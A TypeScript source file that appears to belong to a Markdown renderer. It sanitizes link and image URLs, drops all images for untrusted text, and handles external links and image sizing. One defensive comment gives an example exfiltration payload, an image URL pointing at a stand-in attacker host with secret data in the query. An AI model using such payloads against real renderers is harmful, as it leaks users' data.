/**
 * How `<Markdown>` treats links and images, as words options. `markdownUrlTransform` decides each
 * URL: the `remoteContent={false}` preset, then the app's `urlTransform`, then `rewriteHref`, which
 * points a link at the app's own page for it. Words checks what comes out, dropping unsafe schemes
 * such as `javascript:` and network paths (`//host`), and escapes the rest. The element hooks then
 * finish the job: a link to another site opens in a new tab, a link whose URL was dropped becomes
 * its text, and an image whose source was dropped becomes its alt text.
 */
import { EXTERNAL_LINK, isExternalHref } from "../links.ts";

/**
 * Decides a link's (`href`) or image's (`src`) URL: the URL to use, or undefined (or a blank
 * string) to drop it. A dropped link renders as its text, and a dropped image as its alt text;
 * `linkedImageUrl` makes an image a link to it instead.
 */
export type UrlTransform = (url: string, key: "href" | "src") => string | undefined;

const KEPT_SCHEMES = new Set(["http:", "https:", "mailto:"]);

/**
 * The `remoteContent={false}` rule, for text an agent or anyone else could have written. Every
 * image is dropped, so rendering fetches nothing: an image like `![](https://attacker/?d=secret)`
 * would send what the text says away as it renders. A link is kept only when it's an in-page
 * anchor (`#notes`) or an absolute `http`, `https` or `mailto` URL, written out in full, so
 * `https:evil.com`, which a browser reads as a path on the page's own origin, becomes
 * `https://evil.com/`. Relative and protocol-relative (`//host`) links are dropped, so the text
 * can't point a click at the app's own pages and actions without spelling out the address; the
 * rule doesn't know the app's origin, so an absolute link to it is kept.
 */
export function withoutRemoteContent(url: string, key: "href" | "src"): string | undefined {
  if (key === "src") {
    return undefined;
  }
  if (url.startsWith("#")) {
    return url;
  }
  try {
    const parsed = new URL(url);
    return KEPT_SCHEMES.has(parsed.protocol) ? parsed.href : undefined;
  } catch {
    // Relative or malformed: it would resolve against the app's own origin.
    return undefined;
  }
}

/**
 * The words `urlTransform` for `<Markdown>`'s options: each URL goes through the
 * `remoteContent={false}` rule when it's off, then `urlTransform`, then, for links, `rewriteHref`,
 * and any step can drop it. A dropped link loses its `href`, which `markdownLink` unwraps to its
 * text. A dropped image keeps an empty `src`, which browsers never fetch, so `markdownImage` can
 * draw its alt text instead.
 */
export function markdownUrlTransform({
  remoteContent = true,
  urlTransform,
  rewriteHref,
}: {
  remoteContent?: boolean | undefined;
  urlTransform?: UrlTransform | undefined;
  rewriteHref?: ((url: string) => string) | undefined;
}): (url: string, key: "href" | "src") => string | null {
  return (url, key) => {
    let result: string | undefined = remoteContent ? url : withoutRemoteContent(url, key);
    if (result !== undefined && urlTransform) {
      result = urlTransform(result, key);
    }
    if (result !== undefined && key === "href" && rewriteHref) {
      result = rewriteHref(result);
    }
    // A blank URL would point at the page itself, so it counts as dropped.
    if (result === undefined || result.trim() === "") {
      return key === "src" ? "" : null;
    }
    return result;
  };
}

/** A words `urlTransform` that passes link targets through `rewriteHref`; images are left alone. */
export function urlTransformFor(
  rewriteHref: (url: string) => string,
): (url: string, key: "href" | "src") => string | null {
  return markdownUrlTransform({ rewriteHref });
}

const EXTERNAL_ATTRIBUTES = Object.entries(EXTERNAL_LINK)
  .map(([name, value]) => ` ${name}="${value}"`)
  .join("");

/**
 * The `a` hook: a link to another site, given what opens it in a new tab, and a link whose URL was
 * dropped, as its text. A picture in it that the app links to is only its words.
 */
export function markdownLink(link: string): string {
  const open = /^<a\b[^>]*>/.exec(link)?.[0] ?? "";
  const html = open + link.slice(open.length).replaceAll(INNER_LINKED_IMAGE, "$1");
  const href = /\shref="([^"]*)"/.exec(open)?.[1];
  if (href === undefined) {
    return open.startsWith('<a data-markdown="a"') && html.endsWith("</a>")
      ? html.slice(open.length, -"</a>".length)
      : html;
  }
  return isExternalHref(href)
    ? `${open.slice(0, -1)}${EXTERNAL_ATTRIBUTES}>${html.slice(open.length)}`
    : html;
}

/** A picture's size in pixels, as far as its author gave one. */
export type ImageSize = { width?: number | undefined; height?: number | undefined };

/** The size at the end of a picture's URL: `#size=250x100`, `#size=250x`, or `#size=x100`. */
const IMAGE_SIZE = /#size=(\d*)x(\d*)$/;

/**
 * A picture's URL with the size its author gave it, for `![alt](url)`, which has no other place
 * for one. `<Markdown>` draws the picture at that size and takes it off the URL.
 */
export function sizedImageUrl(url: string, { width, height }: ImageSize): string {
  return width || height ? `${url}#size=${width ?? ""}x${height ?? ""}` : url;
}

/** A picture's URL without the size `sizedImageUrl` wrote on it. */
export function unsizedImageUrl(url: string): string {
  return url.replace(IMAGE_SIZE, "");
}

/** The end of a picture's URL that says to link to it rather than load it. */
const LINKED_IMAGE = "#show=link";

/**
 * A picture's URL, for an app's `urlTransform` to return for one its pages won't load: `<Markdown>`
 * draws a link to it in its place, with its description and the site it's on, led by a picture icon.
 */
export function linkedImageUrl(url: string): string {
  return `${unsizedImageUrl(url)}${LINKED_IMAGE}`;
}

const escapeText = (text: string) =>
  text.replaceAll("&", "&amp;").replaceAll("<", "&lt;").replaceAll(">", "&gt;");

/** The last part of a URL's path as someone named the file, or null when it has none. */
function fileName({ pathname }: URL): string | null {
  const last = pathname.split("/").at(-1) ?? "";
  try {
    return decodeURIComponent(last) || null;
  } catch {
    return last;
  }
}

/** A link to a picture on another site: "A chart (pictures.example)", or its file's name. */
function linkedImage(escapedUrl: string, escapedAlt: string): string {
  const url = URL.parse(escapedUrl.replaceAll("&amp;", "&"));
  if (!url) {
    return escapedAlt;
  }
  const name = escapedAlt.trim() || escapeText(fileName(url) ?? "Picture");
  return `<a data-markdown="a" data-linked-image href="${escapedUrl}"${EXTERNAL_ATTRIBUTES}>${name} (${escapeText(url.host)})</a>`;
}

/** A link to a picture inside another link, which HTML can't hold, as its words. */
const INNER_LINKED_IMAGE = /<a data-markdown="a" data-linked-image [^>]*>([^<]*)<\/a>/g;

/**
 * The `img` hook: an image whose source was dropped (left empty by `markdownUrlTransform`), as its
 * alt text, which words has already escaped, one the app links to (`linkedImageUrl`) as that link,
 * and one with a size (`sizedImageUrl`) at that size.
 */
export function markdownImage(html: string): string {
  const src = /^<img data-markdown="img" src="([^"]*)"/.exec(html)?.[1];
  if (src?.endsWith(LINKED_IMAGE)) {
    const alt = /\salt="([^"]*)"/.exec(html)?.[1] ?? "";
    return linkedImage(src.slice(0, -LINKED_IMAGE.length), alt);
  }
  if (/^<img data-markdown="img" src=""/.test(html)) {
    return /\salt="([^"]*)"/.exec(html)?.[1] ?? "";
  }
  return html.replace(/\ssrc="([^"]*)"/, (attribute, url: string) => {
    const [, width, height] = IMAGE_SIZE.exec(url) ?? [];
    if (!width && !height) {
      return attribute;
    }
    // The stylesheet's `height: auto` keeps the picture's shape on a narrow screen, and so would
    // undo a height that comes without a width.
    const size = width
      ? ` width="${width}"${height ? ` height="${height}"` : ""}`
      : ` style="max-height: ${height}px"`;
    return ` src="${unsizedImageUrl(url)}"${size}`;
  });
}
